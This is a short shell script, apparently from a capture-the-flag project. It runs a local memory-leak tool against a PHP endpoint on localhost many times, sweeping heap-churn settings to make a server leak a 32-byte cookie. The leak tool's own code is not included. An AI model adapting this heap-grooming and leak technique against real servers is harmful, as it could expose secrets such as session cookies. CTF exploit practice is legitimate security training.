#!/bin/sh
# The shape knobs (-n, -ulen, -huge, -fsize, -foff, -fill, -sname) are all flat
# on both the container oracle and the instance: the cookie is 32 bytes. The
# remaining free variable is how the child's heap is aged before the A/B pair,
# so sweep the churn traffic that runs between the warmup and the measured pair.
cd /home/lak/projects/nc3ctf || exit 1
out=tmp/ctchurn.tsv
: > "$out"
for cs in 24 200 1000 4000 20000; do
  for cf in 4 32 250 1000; do
    for cc in 0 1 3 8 24; do
      row=$(./bin/dgwsleak3 -host 127.0.0.1:8092 -path /live.php -plain \
        -huge 64 -ulen 4096 -n 841 -fsize 64 -foff 0 -pairs 1 -warmup 2 \
        -churnsize "$cs" -churnfields "$cf" -churn "$cc" 2>&1 | tail -1)
      printf 'cs=%s cf=%s cc=%s\t%s\n' "$cs" "$cf" "$cc" "$row" >> "$out"
    done
  done
done
echo CTCHURN-done >> "$out"
